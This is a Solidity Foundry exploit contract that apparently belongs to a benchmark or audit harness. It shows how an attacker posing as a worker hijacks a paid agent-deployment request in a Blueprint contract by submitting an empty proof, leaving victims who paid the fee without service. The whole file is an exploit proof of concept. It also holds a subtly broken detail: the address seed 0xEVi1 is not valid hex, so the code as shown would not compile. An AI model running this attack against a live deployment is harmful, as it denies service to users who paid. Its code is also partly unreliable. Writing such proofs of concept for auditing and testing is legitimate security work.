// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L14_r1 is ExhibitHarness {
    address victimA;
    address victimB;
    address attacker;
    address legitWorker;
    uint256 constant COST = 1e18;

    function _paidAgent(address user, bytes32 pid) private returns (bytes32 rid) {
        mockToken.mint(user, 10 * COST);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        rid = blueprint.createAgentWithToken(pid, "cHJvcG9zYWw=", address(0), "https://server.crestal.network", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        victimA = vm.addr(0xB0B1);
        victimB = vm.addr(0xB0B2);
        attacker = vm.addr(0xEVi1);
        legitWorker = workerAddress;

        // admin configures payment (real calls)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        _victim(victimA);
        _victim(victimB);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pidA = bytes32(uint256(0x1111));
        bytes32 pidB = bytes32(uint256(0x2222));
        bytes32 ridA = _paidAgent(victimA, pidA);
        bytes32 ridB = _paidAgent(victimB, pidB);

        // both victims paid the create-agent fee
        assertEq(mockToken.balanceOf(victimA), 9 * COST, "victimA did not pay");
        assertEq(mockToken.balanceOf(victimB), 9 * COST, "victimB did not pay");

        // ---- probe BEFORE attack: legit worker claims a fresh request ----
        bytes memory dataA = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, ridA);
        vm.prank(legitWorker);
        bool okBefore = _probe("legitWorkerClaimsFreshRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not claim before attack");

        // ---- attack: malicious worker claims request B and submits JUNK (empty) proof ----
        vm.startPrank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pidB, ridB);
        assertTrue(accepted, "attacker claim failed");
        // junk/empty proof: no content validation -> falsely finalizes the request
        blueprint.submitProofOfDeployment(pidB, ridB, "");
        vm.stopPrank();

        // request B is now marked GeneratedProof with an EMPTY proof string
        (BlueprintCore.DeploymentStatus memory st,) = blueprint.requestDeploymentStatus(ridB);
        assertEq(uint256(st.status), 4, "junk proof did not finalize request"); // Status.GeneratedProof
        assertEq(st.deployWorkerAddr, attacker, "worker not hijacked");
        assertEq(bytes(blueprint.getDeploymentProof(ridB)).length, 0, "proof should be empty junk");

        // ---- probe AFTER attack: legit worker tries to claim the still-fresh request B ----
        bytes memory dataB = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, ridB);
        vm.prank(legitWorker);
        bool okAfter = _probe("legitWorkerClaimsFreshRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker could still claim after junk-proof attack");

        // victims paid but received no real deployment proof / service
        assertEq(mockToken.balanceOf(victimA), 9 * COST);
        assertEq(mockToken.balanceOf(victimB), 9 * COST);
        assertTrue(attacker != address(0));
    }
}
